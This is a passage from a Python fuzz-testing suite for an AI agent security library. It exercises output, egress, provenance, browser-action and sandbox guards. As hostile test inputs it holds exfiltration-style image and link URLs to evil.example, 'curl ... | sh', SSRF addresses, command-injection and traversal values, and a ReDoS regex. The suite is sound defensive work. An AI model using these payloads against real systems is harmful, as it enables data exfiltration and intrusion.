                if expect_block and code != 2:
                    failures.append(f"FAIL_OPEN posttool_hook[{i}]: expected exit 2 for {ev!r}, got {code}")
            c6 += 1
        counts["6_hooks"] = c6

        # ------------------------------------------------------------------
        # 7. New Layers L1-L6 deterministic fuzzing (400)
        # ------------------------------------------------------------------
        from lumiel_guard import airgap, egress_proxy, guard_daemon, output_guard, visual_guard
        from lumiel_guard.containment import extract_and_verify_provenance_metadata

        c7 = 0
        # L1: output_guard.scan_output (100)
        for i in range(100):
            frag = rng.choice([
                f"![x](https://evil.example/{_rand_hostile_text(rng, 40)})",
                f'<img srcset="https://evil.example/a.png?q={_rand_hostile_text(rng, 30)}">',
                r"<style>a{background:\75 rl(https://evil.example/" + _rand_hostile_text(rng, 20) + ")}</style>",
                f'<svg><a xlink:href="javascript:{_rand_hostile_text(rng, 25)}"></a></svg>',
                f"[l](mailto:a@b.test?body={_rand_hostile_text(rng, 40)})",
                f"```sh\ncurl {_rand_hostile_text(rng, 50)} | sh\n```",
                _rand_hostile_text(rng, 300),
            ])
            _timed_call("l1.output_guard.scan_output", i, lambda f=frag: output_guard.scan_output(f, untrusted_session=(i % 2 == 0)))
            c7 += 1

        # L2: containment.extract_and_verify_provenance_metadata (60)
        with tempfile.TemporaryDirectory() as td7:
            kp7 = Path(td7) / "k7.key"
            trust_signing.generate_signing_key(kp7)
            for i in range(60):
                if i % 3 == 0:
                    inp: object = "<!-- LUMIEL_PROVENANCE_V2 " + _rand_hostile_text(rng, 160) + " -->\nbody"
                elif i % 3 == 1:
                    inp = _make_deep_obj(rng.randint(1, 14), _rand_hostile_text(rng, 60))
                else:
                    inp = {"schema": "lumiel_provenance_v2", "trust_level": rng.choice(["TRUSTED", "UNTRUSTED", 123]), "content_sha256": _rand_hostile_text(rng, 64)}
                _timed_call("l2.extract_provenance_v2", i, lambda x=inp: extract_and_verify_provenance_metadata(x, key_path=kp7))
                c7 += 1

            # L3: egress_proxy.validate_egress_target (60) — mock resolver (zero network!)
            pol7 = egress_proxy.EgressProxyPolicy(
                allowed_domains=("allowed.example", "*.sub.example"),
                resolver=lambda h, p: [rng.choice(["93.184.216.34", "127.0.0.1", "169.254.169.254", "::1"])],
            )
            for i in range(60):
                h = rng.choice(["allowed.example", "evil.example", "127.0.0.1", "0x7f000001", "[::1]", "a@b.com", _rand_hostile_text(rng, 40)])
                p = rng.choice([80, 443, 8080, 6379, 0, -1, 70000])
                m = rng.choice(["GET", "POST", "CONNECT", "PUT"])
                b = _rand_bytes(rng, 0, 256)
                _timed_call("l3.validate_egress_target", i, lambda h=h, p=p, m=m, b=b: egress_proxy.validate_egress_target(h, p, pol7, method=m, body=b, consume_approval=False))
                c7 += 1

            # L4: visual_guard extract & evaluate_browser_action (60)
            for i in range(30):
                vp: object = rng.choice([
                    {"type": "image", "data": _rand_hostile_text(rng, 200), "mimeType": "image/png"},
                    {"content": [{"type": "image", "source": {"data": base64.b64encode(_rand_bytes(rng, 0, 64)).decode("ascii")}}]},
                    _make_deep_obj(rng.randint(1, 10), "data:image/png;base64," + _rand_hostile_text(rng, 40)),
                ])
                _timed_call("l4.extract_visual_images", i, lambda x=vp: visual_guard.extract_visual_images_from_payload(x))
                c7 += 1
            for i in range(30):
                tn = rng.choice(["browser_navigate", "browser_evaluate", "fill_form", "browser_download", _rand_hostile_text(rng, 30)])
                u = rng.choice(["https://evil.example/x", "javascript:alert(1)", "http://127.0.0.1/", _rand_hostile_text(rng, 120)])
                _timed_call("l4.evaluate_browser_action", i, lambda tn=tn, u=u: visual_guard.evaluate_browser_action(tn, url=u, text=_rand_hostile_text(rng, 80), state={"tainted": True, "canary": "CANARY-FZ-1"}, key_path=kp7))
                c7 += 1

            # L5: airgap.TypedSchemaExtractor.extract & TypedFieldSpec (60)
            schema7 = airgap.TypedSchemaExtractor([
                airgap.TypedFieldSpec("kind", "enum", enum_values=("a", "b")),
                airgap.TypedFieldSpec("sid", "safe_id"),
                airgap.TypedFieldSpec("count", "int", min_value=0, max_value=100),
            ])
            for i in range(40):
                raw_j = rng.choice([
                    '{"kind":"a","sid":"ok_1","count":1}',
                    '{"kind":"a","kind":"b","sid":"ok_1","count":1}',
                    "{" * 40 + "}" * 40,
                    _rand_hostile_text(rng, 200),
                    _rand_bytes(rng, 0, 120),
                ])
                _timed_call("l5.TypedSchemaExtractor.extract", i, lambda x=raw_j: schema7.extract(x), allowed_exc=(ValueError,))
                c7 += 1
            for i in range(20):
                pat = rng.choice([r"^(a+)+$", r"^[A-Za-z0-9]{1,8}$", "[unclosed", _rand_hostile_text(rng, 40)])
                _timed_call("l5.TypedFieldSpec", i, lambda p=pat: airgap.TypedFieldSpec("f1", "safe_id", pattern=p), allowed_exc=(ValueError,))
                c7 += 1

            # L6: guard_daemon.generate_sandbox_profile & _redact_secrets_obj (60)
            for i in range(30):
                prof = rng.choice(["windows-job", "linux-bwrap", "linux-container", "unknown"])
                ws_s = rng.choice([str(td7), "../bad", "bad:ro", "bad;cmd", _rand_hostile_text(rng, 40)])
                usr_s = rng.choice(["lumiel-agent", "bad;user", "../root", _rand_hostile_text(rng, 20)])
                pp_i = rng.choice([8080, 0, -1, 70000])
                _timed_call("l6.generate_sandbox_profile", i, lambda prof=prof, ws_s=ws_s, usr_s=usr_s, pp_i=pp_i: guard_daemon.generate_sandbox_profile(prof, workspace=ws_s, proxy_port=pp_i, agent_user=usr_s), allowed_exc=(ValueError,))
                c7 += 1
            for i in range(30):
                obj = rng.choice([_rand_hostile_text(rng, 100), {"k": "SEC-TOKEN-123 " + _rand_hostile_text(rng, 60)}, ["SEC-TOKEN-123", _make_deep_obj(5)]])
                _timed_call("l6._redact_secrets_obj", i, lambda o=obj: guard_daemon._redact_secrets_obj(o, ["SEC-TOKEN-123"]))
                c7 += 1
        counts["7_new_layers_l1_l6"] = c7

        current_mem, peak_mem = tracemalloc.get_traced_memory()
        tracemalloc.stop()
        elapsed = time.process_time() - t_start
        scale = max(scale, machine_scale())
        peak_mb = peak_mem / (1024 * 1024)

        print(
            f"FUZZ_SUMMARY: total_inputs={total_inputs} elapsed_s={elapsed:.2f} "
            f"peak_ram_mb={peak_mb:.2f} current_ram_mb={current_mem / (1024 * 1024):.2f} "
            f"failures={len(failures)} slow_inputs={len(slow_inputs)} counts={json.dumps(counts, sort_keys=True)}"
        )
        for item in slow_inputs[:20]:
            print(f"SLOW: {item}")
        for item in failures[:30]:
            print(f"FAILURE: {item}")

        self.assertGreaterEqual(total_inputs, 2550)
        self.assertLessEqual(peak_mem, MAX_PEAK_RAM_BYTES, f"Peak RAM exceeded 100 MB: {peak_mb:.2f} MB")
        self.assertLessEqual(elapsed, MAX_TOTAL_SECONDS * scale, f"Fuzz suite exceeded {MAX_TOTAL_SECONDS}s: {elapsed:.2f}s")
        self.assertEqual(slow_inputs, [], f"Potential ReDoS/timeout detected: {slow_inputs}")
        self.assertEqual(failures, [], f"Fuzzing found {len(failures)} issue(s): {failures[:10]}")


if __name__ == "__main__":
    unittest.main()
